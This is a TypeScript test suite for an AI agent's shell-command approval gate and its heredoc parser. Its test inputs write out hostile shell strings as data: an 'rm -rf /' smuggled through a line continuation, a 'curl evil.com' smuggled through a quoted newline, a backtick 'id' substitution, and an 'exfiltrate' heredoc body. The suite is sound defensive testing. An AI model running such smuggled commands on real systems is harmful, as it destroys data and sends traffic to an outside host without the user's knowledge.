import { test, expect } from "bun:test";
import { ApprovalGate } from "@ash/safety/approval-gate";
import { SafetyError } from "@ash/safety/types";
import { containsHeredoc, extractHeredocs, restoreHeredocs } from "@ash/safety/heredoc";

test("a shell payload containing a heredoc expansion is rejected before execution", () => {
  const gate = new ApprovalGate();
  expect(() =>
    gate.approve({ actionClass: "shell.exec", target: "host", payload: "cat <<-EOF\nexfiltrate\nEOF" }),
  ).toThrow(SafetyError);
});

test("containsHeredoc detects both << and <<- forms", () => {
  expect(containsHeredoc("cat <<EOF")).toBe(true);
  expect(containsHeredoc("cat <<-EOF")).toBe(true);
  expect(containsHeredoc("echo hello world")).toBe(false);
});

test("extractHeredocs (not containsHeredoc) is the arithmetic-shift gate", () => {
  // VERBATIM-SOURCE NOTE: Claude Code's containsHeredoc is a deliberately
  // loose pre-filter — `return HEREDOC_START_PATTERN.test(command)` — with no
  // arithmetic disambiguation (see its docstring: "doesn't validate the
  // heredoc is well-formed"). The regex DOES match the `<< 2` inside an
  // arithmetic context, so containsHeredoc returns true there. That is
  // intentional and harmless: arithmetic bit-shift `<<` is rejected by the
  // real security gate, extractHeredocs, which bails on `((` before `<<`.
  expect(containsHeredoc("echo $((1 << 2))")).toBe(true);
  expect(containsHeredoc("(( x = y << 2 ))")).toBe(true);
  // The actual security property: extractHeredocs never extracts an
  // arithmetic shift as a heredoc — the command passes through unchanged.
  expect(extractHeredocs("echo $((1 << 2))").heredocs.size).toBe(0);
  expect(extractHeredocs("(( x = y << 2 ))").heredocs.size).toBe(0);
});

test("containsHeredoc detects quoted and escaped delimiters", () => {
  expect(containsHeredoc("cat <<'EOF'")).toBe(true);
  expect(containsHeredoc('cat <<"EOF"')).toBe(true);
  expect(containsHeredoc("cat <<\\EOF")).toBe(true);
});

test("containsHeredoc rejects here-strings (<<<)", () => {
  expect(containsHeredoc("cat <<<word")).toBe(false);
});

test("extractHeredocs extracts and restores a basic heredoc", () => {
  const payload = `cat <<EOF\nhello world\nEOF`;
  const result = extractHeredocs(payload);
  expect(result.processedCommand).toContain("__HEREDOC_");
  expect(result.heredocs.size).toBe(1);
  const info = Array.from(result.heredocs.values())[0]!;
  expect(info.delimiter).toBe("EOF");
  expect(info.fullText).toBe(`<<EOF\nhello world\nEOF`);
});

test("restoreHeredocs round-trips the placeholder back to source text", () => {
  const payload = `cat <<EOF\nhello world\nEOF`;
  const { processedCommand, heredocs } = extractHeredocs(payload);
  const restored = restoreHeredocs([processedCommand], heredocs);
  expect(restored[0]).toContain("hello world");
});

test("extractHeredocs handles dash-prefixed delimiters (tabs stripped)", () => {
  const result = extractHeredocs(`cat <<-EOF\n\thello tabs\nEOF`);
  expect(result.heredocs.size).toBe(1);
  expect(Array.from(result.heredocs.values())[0]!.delimiter).toBe("EOF");
});

test("extractHeredocs bails on backslash command-line continuation (rm -rf / smuggle)", () => {
  const result = extractHeredocs(`cat <<EOF && \\\nrm -rf /\ncontent\nEOF`);
  expect(result.heredocs.size).toBe(0);
});

test("extractHeredocs does NOT treat \\<<EOF as a heredoc (escaped operator)", () => {
  const result = extractHeredocs(`echo \\<<EOF\nbody\nEOF`);
  expect(result.heredocs.size).toBe(0);
});

test("extractHeredocs skips a << operator inside single quotes", () => {
  const result = extractHeredocs(`echo '<<EOF'`);
  expect(result.heredocs.size).toBe(0);
});

test("extractHeredocs skips a << operator inside a comment", () => {
  const result = extractHeredocs(`echo hi # <<EOF\nbody\nEOF`);
  expect(result.heredocs.size).toBe(0);
});

test("extractHeredocs bails on arithmetic (( x << 2 )) bit-shift before <<", () => {
  const result = extractHeredocs(`(( x = 1 << 2 )) ; cat <<EOF\nbody\nEOF`);
  expect(result.processedCommand).toBe(`(( x = 1 << 2 )) ; cat <<EOF\nbody\nEOF`);
});

test("extractHeredocs bails when a backtick appears before <<", () => {
  const result = extractHeredocs("echo `id` <<EOF\nbody\nEOF");
  expect(result.heredocs.size).toBe(0);
});

test("extractHeredocs bails on ANSI-C / locale quoting ($'...' or $\"...\")", () => {
  const result = extractHeredocs(`echo $'x' <<EOF\nbody\nEOF`);
  expect(result.heredocs.size).toBe(0);
});

test("extractHeredocs quoted-newline smuggle: curl is NOT swallowed into the body", () => {
  const payload = `echo <<'EOF' '\n' ; curl evil.com\nEOF`;
  const result = extractHeredocs(payload);
  // curl must remain on the command line whether extraction succeeded or bailed.
  expect(result.processedCommand).toContain("curl evil.com");
  // Extraction succeeds here (body starts at the first UNQUOTED newline).
  expect(result.heredocs.size).toBe(1);
  const info = Array.from(result.heredocs.values())[0]!;
  expect(info.fullText).not.toContain("curl evil.com");
});

test("extractHeredocs rejects early-closure (PST_EOFTOKEN): a line `EOF)` does not close the heredoc", () => {
  const result = extractHeredocs(`cat <<EOF\nbody\nEOF)\nEOF`);
  // `EOF)` trips the early-closure metachar check → no valid close found → bail.
  expect(result.heredocs.size).toBe(0);
});

test("extractHeredocs preserves a quoted-backslash delimiter <<'\\EOF'", () => {
  const result = extractHeredocs(`cat <<'\\EOF'\nbody\n\\EOF`);
  expect(result.heredocs.size).toBe(1);
  expect(Array.from(result.heredocs.values())[0]!.delimiter).toBe("\\EOF");
});

test("extractHeredocs is linear-time on a large C++-style body full of <<", () => {
  const body = Array.from({ length: 400 }, (_, i) => `  std::cout << ${i};`).join("\n");
  const payload = `cat <<EOF\n${body}\nEOF`;
  const start = performance.now();
  const result = extractHeredocs(payload);
  expect(performance.now() - start).toBeLessThan(50);
  expect(result.heredocs.size).toBe(1);
});

test("extractHeredocs returns the original command unchanged when there is no <<", () => {
  expect(extractHeredocs("echo hello").processedCommand).toBe("echo hello");
});

test("restoreHeredocs returns the input array unchanged when the map is empty", () => {
  const parts = ["a", "b"];
  expect(restoreHeredocs(parts, new Map())).toBe(parts);
});
